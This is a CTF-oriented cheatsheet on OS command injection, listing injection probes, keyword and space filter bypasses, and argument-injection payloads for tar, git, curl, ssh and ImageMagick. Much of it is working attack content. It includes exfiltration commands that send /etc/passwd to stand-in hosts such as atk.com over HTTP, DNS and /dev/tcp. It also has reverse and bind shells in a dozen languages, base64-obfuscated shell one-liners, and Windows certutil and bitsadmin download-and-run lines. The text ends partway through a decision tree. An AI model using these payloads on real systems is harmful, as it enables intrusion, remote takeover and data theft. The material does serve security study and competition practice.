# OS Command Injection / Shell Injection — Hard CTF Web Cheatsheet

> Turn `system($user_input)` / `subprocess.call(...)` / `child_process.exec(...)` / `Runtime.exec(...)` into RCE. Easy CTF: `;` + `id`. Hard CTF: argument injection without metachars + blind OOB + WAF + non-interactive shell + symlinked binaries — and you still need a stable reverse shell.

---

## 0. The CTF mental model (read this first)

Every command-injection challenge has 5 walls:

1. **Sink wall** — does user input reach a shell? Distinguishing:
   - `system("cmd " + input)` — concat into shell → full metachar injection.
   - `Runtime.exec(arr)` — array exec, no shell parsing → only *argument* injection.
   - `subprocess.run([...], shell=False)` — array, no shell → arg-only.
   - `exec("cmd " + input)` w/o `shell=True` (Python) — same.
2. **Shell wall** — which shell? (`bash`, `sh`→`dash`, `zsh`, `cmd.exe`, `powershell`.) Each has different metacharacters + bypass arsenal.
3. **Filter wall** — keywords/chars blacklist. Bypass via wildcards / brace expansion / variable expansion / encoding.
4. **Output wall** — do you SEE command output? In-band, blind boolean, blind time, OOB?
5. **Containment wall** — privilege (uid, container, chroot, jail, seccomp) + egress (firewall). Often blocks the "easy" reverse shell.

Easy CTF = wall 1 only. Hard CTF = walls 3+4+5 stacked.

### Signals it's a command injection challenge

- App takes any of: `host`, `domain`, `ip`, `url`, `path`, `file`, `filename`, `command`, `cmd`, `arg`, `option`, `format`, `query`, `lang` and processes it server-side.
- Network features: ping, traceroute, nslookup, whois, curl, wget, dig.
- File processing: convert (ImageMagick), thumbnail (ffmpeg), compress (zip/tar), pdf-extract.
- "Run script" / "execute job" / "trigger pipeline" features.
- Errors mentioning `sh: 1:`, `bash:`, `/bin/sh`, `Cannot fork`, `command not found`.
- App written in language with easy-shell calls (PHP, Python, Node, Ruby, Perl).
- Admin/log viewer that runs `tail` / `grep` server-side.

### Identification — quick probes

```
;id
| id
& id
&& id
|| id
`id`
$(id)
{id,}
"$(id)"
'$(id)'
<(id)
>(id)

%0aid
%0a id
%0d%0a id

;sleep 5
|sleep 5
&&sleep 5
||sleep 5
$(sleep 5)
`sleep 5`
```

For each: send → check response time (if `sleep 5` adds 5s → blind RCE).

---

## 1. Shell-metachar primer

### 1.1 Command separators

| Char | Meaning                                                         | Shells   |
|------|-----------------------------------------------------------------|----------|
| `;`  | Sequence (run B after A regardless)                              | bash/sh/zsh/fish |
| `&`  | Run A in background, then B                                      | bash/sh/zsh/cmd |
| `&&` | Run B if A succeeded                                              | bash/sh/zsh/cmd |
| `\|` | Pipe A's stdout to B's stdin (B runs regardless)                 | bash/sh/zsh/cmd |
| `\|\|`| Run B if A failed                                                | bash/sh/zsh/cmd |
| `\n` | Newline (statement terminator)                                   | All shells |
| `\r` | Carriage return — sometimes ignored, sometimes works             | bash       |
| `(...)` | Subshell                                                       | bash/sh/zsh |
| `{ ...; }` | Group (in current shell)                                    | bash/sh/zsh |
| `,` (newline in `cmd.exe`) | Sequence                                       | cmd        |

### 1.2 Command substitution

```
`cmd`                     (POSIX, all sh)
$(cmd)                    (POSIX, more modern; allows nesting)
$(< file)                 (read file in bash)
```

### 1.3 Redirection

```
>  file        overwrite
>> file        append
<  file        read
2> file        stderr
&> file        both stdout+stderr
2>&1           merge stderr→stdout
< <(cmd)       process substitution
> >(cmd)
```

### 1.4 Globbing / wildcards

```
*              any chars
?              any single char
[abc]          one of
{a,b,c}        brace expansion
```

### 1.5 Variable expansion

```
$VAR
${VAR}
${PATH:0:1}            substring
$IFS                   internal field separator (usually space/tab/newline)
${IFS%??}              IFS-derived single char
```

### 1.6 Quoting

```
'literal'      no expansion
"$VAR"         var expansion, no glob
\\$            escape
$'...'         ANSI-C quoting
$"..."         i18n string
```

---

## 2. Per-language sink table

| Language | Sink                                          | Shell parsed? | Notes                              |
|----------|-----------------------------------------------|---------------|------------------------------------|
| PHP      | `system($x)`                                  | YES (default) | Returns last line, echoes output   |
| PHP      | `exec($x)`                                    | YES           | Returns last line; output in arg 2 |
| PHP      | `passthru($x)`                                | YES           | Streams raw bytes                  |
| PHP      | `shell_exec($x)` or `` `$x` ``                | YES           | Returns full output                |
| PHP      | `popen($x, 'r')`                              | YES           | File-handle to output              |
| PHP      | `proc_open($x, ...)`                          | YES           | Most flexible                      |
| PHP      | `escapeshellarg`/`escapeshellcmd`            | Partial defense | **Often bypassable** (see §6.1)  |
| Python   | `os.system(x)`                                | YES (`/bin/sh`)| Always shell-parsed                |
| Python   | `os.popen(x)`                                 | YES           | Same                               |
| Python   | `subprocess.call(x, shell=True)`              | YES           | Shell mode                         |
| Python   | `subprocess.run(x, shell=True)`               | YES           | Shell mode                         |
| Python   | `subprocess.Popen(x, shell=True)`             | YES           | Shell mode                         |
| Python   | `subprocess.run([x, ...], shell=False)`       | NO            | **Argument injection only**        |
| Python   | `subprocess.run(x, shell=False)`              | NO            | Splits on spaces; arg only         |
| Python   | `commands.getoutput(x)` (py2)                 | YES           |                                    |
| Python   | `eval(x)` / `exec(x)`                         | NO (Python)   | But: `__import__('os').system(...)` |
| Node     | `child_process.exec(cmd, ...)`                | YES (shell mode default) |                          |
| Node     | `child_process.execSync(cmd, ...)`            | YES           |                                    |
| Node     | `child_process.spawn(cmd, args, {shell:true})`| YES           |                                    |
| Node     | `child_process.spawn(cmd, args)` (no shell)   | NO            | Arg-only                           |
| Node     | `child_process.spawnSync` w/o `shell:true`    | NO            | Arg-only                           |
| Node     | `eval(x)` / `Function(x)()`                   | NO (JS)       | But pivot to require('child_process')|
| Ruby     | `system(x)`                                   | Depends       | One-arg → shell; multi-arg → exec  |
| Ruby     | `` `cmd #{x}` ``                              | YES           |                                    |
| Ruby     | `%x[cmd #{x}]`                                | YES           |                                    |
| Ruby     | `exec(x)`                                     | Depends       | Same as system                     |
| Ruby     | `IO.popen(x)`                                 | Depends       |                                    |
| Ruby     | `eval(x)`                                     | NO (Ruby)     |                                    |
| Java     | `Runtime.getRuntime().exec("cmd " + x)`       | **NO** (no shell wrapper, splits on space) | Arg injection only |
| Java     | `Runtime.getRuntime().exec(new String[]{...})`| NO            | Arg-only                           |
| Java     | `ProcessBuilder("sh","-c","cmd " + x).start()`| YES           | Full shell                         |
| Java     | `ScriptEngine.eval(x)`                        | JS (Nashorn)  | Eval JS, then pivot                |
| Go       | `exec.Command("cmd", args...)`                | NO            | Arg-only                           |
| Go       | `exec.Command("sh","-c", "cmd " + x)`         | YES           |                                    |
| Perl     | `system("cmd $x")`                            | YES           |                                    |
| Perl     | `` `cmd $x` ``                                | YES           |                                    |
| Perl     | `open(F, "$x|")`                              | YES (pipe form)| Classic Perl injection             |
| .NET     | `Process.Start("cmd", "/c " + x)`             | YES           |                                    |
| .NET     | `Process.Start(new ProcessStartInfo("cmd","/c " + x))` | YES   |                                    |
| .NET     | `Process.Start(filename, arguments)`           | NO            | Arg-only                           |

**Java's `Runtime.exec(String)`** is the famous footgun — it splits on space, so `Runtime.exec("ping " + userInput)` is NOT shell-injectable in the classic sense, but **argument-injectable** (see §7).

---

## 3. Detection arsenal — universal

### 3.1 In-band (output reflected)

```
;id
;whoami
;cat /etc/passwd
;hostname
;uname -a
| id
&& id
|| id
$(id)
`id`
```

Test newline:

```
%0a id
%0d%0a id
%0a%20id
```

### 3.2 Blind via time

```
;sleep 5
| sleep 5
&& sleep 5
$(sleep 5)
`sleep 5`
```

Threshold: 2× normal response time. Repeat 2× to denoise.

### 3.3 Blind via OOB (DNS / HTTP)

```
;curl http://x.atk.com/
;wget http://x.atk.com/
;nslookup x.atk.com
;host x.atk.com
;dig x.atk.com
;ping -c 1 x.atk.com
;getent hosts x.atk.com
```

Burp Collaborator / interactsh client receives → blind RCE confirmed.

### 3.4 Blind via file write to webroot

```
;touch /var/www/html/x
;echo pwned > /tmp/p
;id > /var/www/html/o.txt
```

Then HTTP GET `/o.txt`. Bypasses no-outbound-egress.

### 3.5 Argument-injection blind

When `;` and `|` are filtered but you can sneak args:

```
ping -c 4 [USER]
                  ↓
ping -c 4 -i 5 attacker.com           (–i = ping interval → time-based)
ping -c 4 -p deadbeef attacker.com    (-p = ping packet payload → log oracle)
```

(See §7.)

---

## 4. WAF/filter bypass arsenal ⭐⭐⭐

### 4.1 Space bypass

| Substitute    | Notes                                   |
|---------------|-----------------------------------------|
| `${IFS}`      | bash/sh internal field separator        |
| `$IFS`        | shorter, but may concat with next word  |
| `$IFS$9`      | terminate IFS, then literal 9 (often safe) |
| `<`           | `cat</etc/passwd` works (input redir)   |
| `<>`          | bash bidirectional                      |
| `{cmd,arg1,arg2}` | brace expansion = `cmd arg1 arg2` w/o space |
| `%09` (tab)   | URL-encoded tab                          |
| `%0a` (LF)    | newline-as-separator (also acts as `;`) |
| `${IFS%??}` `${IFS//$'\\t'/}` | extracted single space       |

Examples:

```
cat</etc/passwd
cat$IFS/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat${IFS}/etc/passwd
ls%09-la
cat%0a/etc/passwd
{ls,-la}
```

### 4.2 Slash bypass (`/` filtered)

```
${HOME:0:1}             → "/"
${PATH:0:1}             → "/" (first char of PATH)
${PWD:0:1}              → "/"
`pwd`/                  → "/" (using cwd)
$(echo$IFS-e$IFS\\x2f)  → "/" via printf
$(printf "\\x2f")       → "/"
echo /etc/passwd | xxd  → use hex
```

```
cat${HOME:0:1}etc${HOME:0:1}passwd
```

### 4.3 Dot bypass (`.` filtered)

```
cat /etc?passwd                 (? wildcard)
cat /etc*passwd                  (* matches /etc/passwd if present)
cat /e?c/p?sswd
cat /etc/[abcdefgh]*sswd
```

### 4.4 Keyword bypass (`cat`, `bash`, `id`, `sh` filtered)

#### Empty string concat

```
c''at /etc/passwd
c""at /etc/passwd
c\\at /etc/passwd
c$@at /etc/passwd
c$*at /etc/passwd
c${u}at /etc/passwd          (where $u is empty)
ca''t /etc/passwd
```

`bash` doesn't interpret `''` as a separator — to *the shell*, `c''at` is `cat`.

#### Variable construction

```
A=cat;$A /etc/passwd
a=c;b=at;$a$b /etc/passwd
```

#### Glob wildcards (path-based)

```
/?in/?at /etc/passwd               → /bin/cat (or /sbin/cat or...)
/???/c?t /etc/passwd               → /bin/cat
/usr/bin/cat → /usr/?in/c?t
/u??/b*n/c?t /etc/passwd

# All in one:
/???/??t /etc/passwd               → /bin/cat
/bin/c?t /etc/passwd               → /bin/cat
/???/cat /etc/passwd
```

#### Brace expansion

```
{cat,/etc/passwd}                  (no space at all)
{l,s}                              → "l" "s" (each a separate arg!)
```

#### Base64 + decode

```
echo Y2F0IC9ldGMvcGFzc3dk|base64 -d|sh
$(echo Y2F0IC9ldGMvcGFzc3dk|base64 -d)
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dk)
```

#### Reverse / printf

```
$(rev<<<dwssap/cte/ tac)
$(printf "cat /etc/passwd")
$(echo "Y2F0Cg==" | base64 -d)
$(xxd -r -p<<<"6361742f6574632f706173737764")
```

#### `${PATH:N:M}` extraction

```bash
PATH=/usr/local/sbin:/usr/local/bin:...
echo ${PATH:0:1}                 → /
echo ${PATH:5:1}                 → o
```

Used for char-by-char construction without literals.

#### Environment / process tricks

```
$0                                 → currently running shell (e.g., "bash" or "sh")
$BASH                              → /bin/bash
$SHELL                             → user's shell
$PATH                              → echo-able
$HOME                              → user home dir
```

### 4.5 Long word bypass via short subset

When `cat` blocked but `ls` allowed:

```
ls /etc | grep passwd > /tmp/x
ls -la /etc/passwd
md5sum /etc/passwd        # gives hash + filename → contents leak via name
head -1 /etc/passwd
od -c /etc/passwd
nl /etc/passwd
hexdump /etc/passwd
xxd /etc/passwd
strings /etc/passwd
awk 1 /etc/passwd
sed '' /etc/passwd
tail /etc/passwd
sort /etc/passwd
shuf /etc/passwd
rev /etc/passwd
column /etc/passwd
fold /etc/passwd
fmt /etc/passwd
expand /etc/passwd
unexpand /etc/passwd
csplit /etc/passwd /^/
paste /etc/passwd
join /etc/passwd /etc/passwd
cmp /etc/passwd /etc/passwd
diff /etc/passwd /dev/null
grep . /etc/passwd
less /etc/passwd                  # may need -F or -X
more /etc/passwd
pr /etc/passwd
busybox cat /etc/passwd
busybox awk 1 /etc/passwd
perl -ne print /etc/passwd
python3 -c "print(open('/etc/passwd').read())"
ruby -e "puts File.read('/etc/passwd')"
```

### 4.6 Comment / null-byte tricks

```
ls #blocked_rest_of_input
ls %00 blocked
ls ; #ls -la                       # second cmd after comment
```

### 4.7 Encoding tricks

```
%20 / %2520 / %2e / %2f                URL encoding (single/double)
%0a / %0d                              CRLF
%09                                    TAB
\x20 / \x0a                            backslash hex (in some langs)
```

### 4.8 Comma trick (in Windows cmd.exe)

```
,id,                                  cmd.exe sometimes accepts , as separator
```

### 4.9 Whitespace via `${IFS}` inside backticks

```
`{cat,/etc/passwd}`
$({cat,/etc/passwd})
```

### 4.10 Read-from-stdin

```
cat<<<$(ls)
sh<<<$(echo "ls /")
bash<<<id
```

---

## 5. Blind RCE — extraction strategies

### 5.1 Time-based bit extraction

```
$(test $(head -c1 /etc/passwd) = "r" && sleep 5)
```

Walk char by char. Repeat for each position.

### 5.2 OOB DNS one-shot

```
$(curl http://`whoami`.atk.com)
$(host `whoami`.atk.com)
$(nslookup `id|base64 -w0|head -c63`.atk.com)
$(dig `cat /etc/passwd | base64 | tr -d '\\n' | head -c200`.atk.com @8.8.8.8)
```

### 5.3 OOB HTTP exfil

```
curl http://atk.com/?d=`cat /etc/passwd|base64 -w0`
wget --post-data="$(cat /etc/passwd)" http://atk.com/
curl -F file=@/etc/passwd http://atk.com/
```

### 5.4 File write to served path

```
cat /etc/passwd > /var/www/html/x.txt
cat /etc/passwd > /usr/share/nginx/html/x.txt
id > /tmp/o && cat /tmp/o
```

Then HTTP GET to read.

### 5.5 No tools? Pure-bash exfil

```
exec 3<>/dev/tcp/atk.com/4444
echo -e "GET /?$(cat /etc/passwd | base64 -w0) HTTP/1.0\r\n\r\n" >&3
cat <&3
```

When `curl`/`wget` missing, `/dev/tcp/host/port` bash builtin works.

### 5.6 ICMP exfil

```
ping -c 1 -p $(echo "hi" | xxd -p) atk.com
```

### 5.7 Side-channel via response status

When response includes status code differing on `0` vs `1`:

```
test $(head -c1 /etc/passwd) = "r" && exit 0 || exit 1
```

App returns 500 on non-zero exit → boolean.

---

## 6. PHP-specific

### 6.1 escapeshellarg/escapeshellcmd bypass ⭐

```php
$cmd = "ls " . escapeshellarg($_GET['x']);
system($cmd);
```

`escapeshellarg` wraps in single quotes and escapes single quotes. So `x` = `'a' && id #` becomes `''a'\\'' && id #'` → safe.

**But:**
- If app combines `escapeshellcmd` and `escapeshellarg` wrong, gaps emerge.
- `escapeshellcmd` does NOT quote — just escapes metachars. Path with space passes through.
- Common bug: `escapeshellcmd` applied to a URL with space → space split → arg injection.

#### Classic example

```php
$cmd = "convert " . escapeshellcmd($_GET['file']) . " out.png";
system($cmd);
```

`file = "in.png -r /etc/passwd"` → after `escapeshellcmd`: same (no metachars). Command becomes:

```
convert in.png -r /etc/passwd out.png
```

`-r` is convert's "read file as text" → flag content in output → arg injection wins.

### 6.2 PHP function-name bypass

When `system`/`exec`/`passthru` blocked by static analyzer:

```
$f = "sys" . "tem"; $f("id");
call_user_func("system","id");
('sys' . 'tem')('id');
['system']('id')[0];               // PHP 7+ array dereference
("system")("id");                  // string function call
```

### 6.3 PHP backtick

```php
echo `id`;                         // backticks = shell_exec
```

### 6.4 disable_functions bypass

When `disable_functions=system,exec,passthru,shell_exec,popen,proc_open` in php.ini:

```
mail()       — sometimes can exec via 5th arg (sendmail params)
imap_open()  — IMAP4 -X option
ld_preload (putenv("LD_PRELOAD=…") + mail/imap to trigger child)
dl()         — load PHP extension
COM/Dotnet   (Windows)
SqlSrv driver
Imagick      with delegate (CVE-2016-3714 "ImageTragick")
GMagick with delegate
```

Use **php-bypass-disable-functions** tool or pwn-PHP-Disable-Functions on GitHub.

### 6.5 open_basedir bypass

When file access restricted:

```
glob("/etc/*")                     // may still list
DirectoryIterator                  // bypass
SplFileObject + chdir              // ?
PHP CVE-specific bypasses          // varies
```

---

## 7. Argument injection (no shell, just args) ⭐⭐⭐

When sink is `Runtime.exec(arr)` / `subprocess.run([...])` — no shell, BUT user input is one of the args. Inject flags that change command behavior.

### 7.1 `curl`/`wget` argument injection

```
URL = http://target/?url=USER
              ↓
curl USER

# Inject:
http://atk.com/ -o /tmp/owned
http://atk.com/ --output /tmp/owned
http://atk.com/ -K /etc/passwd          (-K reads config from file → file disclosure via error)
http://atk.com/ --upload-file /etc/passwd
http://atk.com/ -F file=@/etc/passwd
http://atk.com/ --proxy attacker.com    (SSRF chain)

wget:
-O /tmp/file_to_overwrite
--use-server-timestamps                  (header-derived)
--use-askpass=/path/to/script            → RCE if --use-askpass executes arbitrary script
```

### 7.2 `ping` argument injection

```
ping USER
↓
-c 1                                     # number of packets
-i 0.1                                   # interval (timing oracle)
-W 5                                     # timeout
-p deadbeef                              # packet payload
-O                                       # report outstanding (timing)
-q -c 1                                  # quiet
```

If output is reflected, `-p` lets you inject hex bytes into ICMP packet (rarely useful but can OOB).

### 7.3 `tar` argument injection ⭐⭐⭐

```
tar -czf /tmp/x USER
                ↓
USER = --checkpoint=1 --checkpoint-action=exec=sh\ shell.sh
```

`--checkpoint-action=exec=` runs arbitrary command. Famous **"tar wildcard" attack**.

### 7.4 `zip` / `unzip`

```
zip USER /tmp/x
        ↓
USER = -T -TT "id"                 # -T = test archive; -TT = exec command on archive
```

### 7.5 `find` argument injection

```
find USER
       ↓
. -name '*.txt' -exec cat /etc/passwd \;
. -fprintf /var/www/html/o.txt %p
```

### 7.6 `git` argument injection

```
git clone USER
git pull USER
git fetch USER
            ↓
--upload-pack='sh -c "id"' .
--receive-pack='sh -c "id"' .
--config-env=HOME=/etc HOME    # CVE-2024-32002 etc.
```

### 7.7 `ssh` argument injection

```
ssh USER
       ↓
-oProxyCommand=/tmp/sh
-oCheckHostIP=no
-oUser=root
```

### 7.8 `convert` (ImageMagick) argument injection

```
convert USER out.png
            ↓
in.png -read|sh\ shell.sh|   # ImageTragick
in.png -write|/var/www/html/x.txt    # write file
```

(CVE-2016-3714 — `ImageTragick`.)

### 7.9 `nmap` / `nikto` / network tools

```
nmap USER
       ↓
-iL /etc/passwd                          # input list from file (then NMAP error shows contents)
-oG /tmp/x                                # grep output → file write
--script= ... = arbitrary script load
```

### 7.10 `7z` / `gzip` / others

Each tool has `--exec` / `--`config / `--upload-file` family. Check man page.

### 7.11 Detection methodology

For every arg-injection sink, test:
- `--help`
- `-V` / `--version`
- An arg starting with `-` that the next "expected arg" might absorb.
- Argument that contains spaces / shell metachars (if quoted properly, no shell — but flags still parse).

---

## 8. Reverse shells (every flavor)

### 8.1 Bash TCP

```bash
bash -i >& /dev/tcp/ATK/9999 0>&1
bash -c 'bash -i >& /dev/tcp/ATK/9999 0>&1'
0<&196;exec 196<>/dev/tcp/ATK/9999; sh <&196 >&196 2>&196
```

URL-encoded for HTTP submission:

```
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATK%2F9999%200%3E%261%27
```

### 8.2 Bash via base64 (best for HTTP)

```
echo -n 'bash -i >& /dev/tcp/ATK/9999 0>&1' | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC9BVEsvOTk5OSAwPiYx

bash -c "{echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9BVEsvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}"
```

This bypasses **most** spaces / quotes / character filters because the inner b64 has no shell metachars.

### 8.3 nc (netcat)

```bash
nc -e /bin/bash ATK 9999
nc ATK 9999 -e /bin/bash
nc -c bash ATK 9999

# OpenBSD nc (no -e):
mkfifo /tmp/f; cat /tmp/f|/bin/sh -i 2>&1|nc ATK 9999 > /tmp/f
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f|/bin/sh -i 2>&1|nc ATK 9999 > /tmp/f
```

### 8.4 Python

```
python -c 'import socket,os,pty;s=socket.socket();s.connect(("ATK",9999));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("sh")'

python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATK",9999));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("bash")'
```

### 8.5 PHP

```
php -r '$s=fsockopen("ATK",9999);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("ATK",9999);system("/bin/sh -i <&3 >&3 2>&3");'
```

### 8.6 Perl

```
perl -e 'use Socket;$i="ATK";$p=9999;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### 8.7 Ruby

```
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATK","9999");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
ruby -rsocket -e 'f=TCPSocket.open("ATK","9999").to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### 8.8 Node.js

```
(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(9999,"ATK",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})();
```

### 8.9 Java

```java
String[] cmd = {"/bin/bash","-c","bash -i >& /dev/tcp/ATK/9999 0>&1"};
Runtime.getRuntime().exec(cmd);
```

### 8.10 Go

```go
package main
import("net";"os/exec";"os")
func main() {
  c,_ := net.Dial("tcp","ATK:9999")
  cmd := exec.Command("/bin/sh","-i")
  cmd.Stdin,cmd.Stdout,cmd.Stderr = c,c,c
  cmd.Run()
  os.Exit(0)
}
```

### 8.11 PowerShell (Windows)

```powershell
$client = New-Object System.Net.Sockets.TCPClient("ATK",9999);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

(One-liner; encode as base64 with `-EncodedCommand`.)

### 8.12 socat (best for TTY upgrade)

```
socat tcp-connect:ATK:9999 exec:bash,pty,stderr,setsid,sigint,sane
```

### 8.13 awk

```
awk 'BEGIN {s = "/inet/tcp/0/ATK/9999"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

### 8.14 Use **https://www.revshells.com**

Online builder — pick host/port/lang → copy/paste.

---

## 9. TTY upgrade (after callback)

`bash -i` reverse shell is a half-broken shell. Make it real:

### 9.1 Python pty

```
python -c 'import pty;pty.spawn("/bin/bash")'
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Then:

```
export TERM=xterm-256color
stty raw -echo; fg
```

(Type `fg` blindly after Ctrl+Z. Now full readline + tab completion + Ctrl-C.)

### 9.2 Script

```
script /dev/null -c bash
```

### 9.3 Socat upgrade (cleanest)

On attacker:

```
socat file:`tty`,raw,echo=0 tcp-listen:9999
```

On victim:

```
socat tcp-connect:ATK:9999 exec:bash,pty,stderr,setsid,sigint,sane
```

Full TTY immediately.

---

## 10. Bind shells

When victim can't connect out (egress firewall) but can listen:

```
# Bash
nc -lvp 4444 -e /bin/bash

# OpenBSD nc (no -e):
mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -l 4444 > /tmp/f

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("0.0.0.0",4444));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Then attacker connects in:

```
nc VICTIM 4444
```

---

## 11. Windows command injection

### 11.1 Metachars

| Char | cmd.exe | PowerShell |
|------|---------|------------|
| `&`  | sep     | bg / sep   |
| `&&` | and     | n/a        |
| `\|` | pipe    | pipe       |
| `\|\|`| or     | n/a        |
| `;`  | sep (PS only) | sep |
| `()` | group   | group      |
| `\``  | n/a     | escape     |

### 11.2 Detection

```
& whoami
&& whoami
| whoami
^ whoami                          (caret = escape, sometimes splits keyword filters)
& systeminfo
& ping -n 5 127.0.0.1             # 5s sleep
```

### 11.3 Caret escape bypass

```
who^ami                           # cmd.exe parses as "whoami"
w^hoami
```

Used to bypass keyword filters that look for literal `whoami`.

### 11.4 PowerShell encoded

```
powershell -EncodedCommand <base64-UTF16LE>
powershell -enc <base64>
```

Encode in Python:
```python
import base64; print(base64.b64encode("whoami".encode("utf-16-le")).decode())
```

### 11.5 Windows reverse shell

```
powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://atk/sh.ps1')"
powershell -nop -w hidden -c "$c=New-Object System.Net.Sockets.TCPClient('ATK',9999); ..." (see §8.11)

# certutil download (LOLBAS)
certutil -urlcache -split -f http://atk/sh.exe sh.exe & sh.exe

# bitsadmin
bitsadmin /transfer x http://atk/sh.exe %TEMP%\sh.exe & %TEMP%\sh.exe
```

### 11.6 LOLBAS — Living Off The Land Binaries (Windows)

`certutil`, `bitsadmin`, `regsvr32`, `mshta`, `rundll32`, `msbuild`, `installutil`, `wmic`, `cmstp`, `forfiles`, `pcwrun`. Bypass app-allowlists.

Reference: https://lolbas-project.github.io

---

## 12. Recent hard-CTF command-injection archetypes (2023–2026)

What "hard cmd injection" looks like in modern HTB / picoCTF / DiceCTF / SekaiCTF / N1CTF / 0CTF / Real-World CTF:

1. **PHP `system("ping " . $_GET['host'])`** with simple `;id` — trivial warmup.
2. **PHP `escapeshellcmd` applied** but command builds with spaces → arg injection (`-r` to curl etc.).
3. **Python `subprocess.run(["ffmpeg", user_input], shell=False)`** → arg injection via ffmpeg.
4. **Node `child_process.execSync('node ' + user_input)`** → spawn child + exfil.
5. **Java `Runtime.exec("ping " + user_input)`** — splits on space, arg-injection only.
6. **Java `ProcessBuilder("sh","-c", "ping " + user_input)`** → full shell.
7. **Ruby `system("convert #{input} out.png")`** → ImageTragick + arg inject.
8. **tar `--checkpoint-action=exec=`** via `tar -czf x.tgz USER_FILES`.
9. **git `--upload-pack` injection** via `git clone USER`.
10. **`find` `-exec` injection** via search feature.
11. **`curl`/`wget` `-o`/`-O`** file-write via "fetch external" feature.
12. **Blind cmd injection with OOB via DNS** — Burp Collaborator catches.
13. **Filter bypass with `${IFS}` + brace expansion** (`{cat,/etc/passwd}`).
14. **Filter bypass with `/?in/?at` wildcards**.
15. **Base64 + bash -c** for full reverse shell despite filter.
16. **PHP disable_functions bypass via Imagick delegate** (ImageTragick).
17. **PHP `escapeshellarg` bypass via second-arg context**.
18. **Argument injection in OAuth / SSO flow** where url passes to curl.
19. **Stored cmd injection in admin "view logs" feature**.
20. **Command injection in PDF "convert to image"** (wkhtmltopdf, ImageMagick).
21. **Header-based injection** (User-Agent / Referer logged + grep'd in shell).
22. **Webhook callback URL** processed through curl with arg injection.
23. **Race-condition + cmd injection** to bypass intermediate validation.
24. **Container escape via cmd injection on `/var/run/docker.sock`**.
25. **Java RCE via ScriptEngine Nashorn `eval`** + then shell command.
26. **Node.js `vm.runInNewContext` escape** + child_process.
27. **Perl backtick injection** in legacy CGI.
28. **Go `exec.Command("sh","-c", url)`** in url-shortener service.
29. **CVE-2022-22965 (Spring4Shell)** — class.module.classLoader manipulation → log-write webshell.
30. **CVE-2021-44228 (Log4Shell)** — JNDI in log → arbitrary class load → RCE.

---

## 13. Tools

| Tool                      | Use                                                              |
|---------------------------|------------------------------------------------------------------|
| **commix**                | Automated cmd injection scanner + exploiter.                     |
| **Burp Collaborator**     | OOB callback (DNS/HTTP) for blind.                               |
| **interactsh-client**     | Self-hosted OOB.                                                  |
| **revshells.com**         | Online reverse-shell builder.                                     |
| **Burp Intruder**         | Brute-force payloads + sleep detection.                          |
| **xxd**, **base64**, **rev**, **printf** | Local payload encoding.                          |
| **gtfobins.github.io**    | Find arg-injection / SUID escapes per binary.                    |
| **lolbas-project.github.io** | Windows equivalents.                                         |
| **HackTricks /pentesting-web/command-injection** | Reference.                            |
| **PayloadsAllTheThings/Command Injection** | Reference.                                    |
| **Linpeas** / **WinPEAS** | Post-shell privesc enum.                                          |
| **socat**                 | Cleanest reverse shell + TTY upgrade.                            |

### 13.1 commix one-liner

```bash
commix -u "http://target.com/?host=INJECT_HERE" --batch
commix -u "http://target.com/" --data="host=INJECT_HERE" --batch
commix -r request.txt --batch
commix -u "http://target.com/?host=INJECT_HERE" --batch --os-shell
commix -u "http://target.com/?host=INJECT_HERE" --batch --technique=B  # blind only
```

---

## 14. Decision tree (top-down per challenge)

```
1. Find sink: any feature that takes user input + does a server-side operation.
   ↓
2. Try cheap shell-metachar injection:
   ;id  |id  &&id  $(id)  `id`  %0aid
   ↓
3. Output reflected? → in-band RCE. Exfil flag.
   ↓
4. Not reflected? → blind:
   a. Sleep oracle: $(sleep 5)
   b. OOB DNS: $(curl x.atk.com) / $(host x.atk.com)
   c. File write to webroot
   ↓
5. Both fail? → identify sink type:
   - Shell concat (PHP system, Python shell=True) → still injectable; escalate filter bypass §4
   - Array exec (Java Runtime.exec, Python shell=False, Go exec.Command) → arg injection §7
   - escapeshellarg/cmd → look for adjacent space → arg injection
   - eval/Function/ScriptEngine → language eval (chain to child_process)
   ↓
6. Filter blocks payload?
   ├─ space → ${IFS} / brace / <
   ├─ /     → ${HOME:0:1}
   ├─ keyword → glob / b64 / wildcards
   ├─ quotes → backticks
   ├─ parens → throw 1 trick (JS) / `cmd` (sh)
   ↓
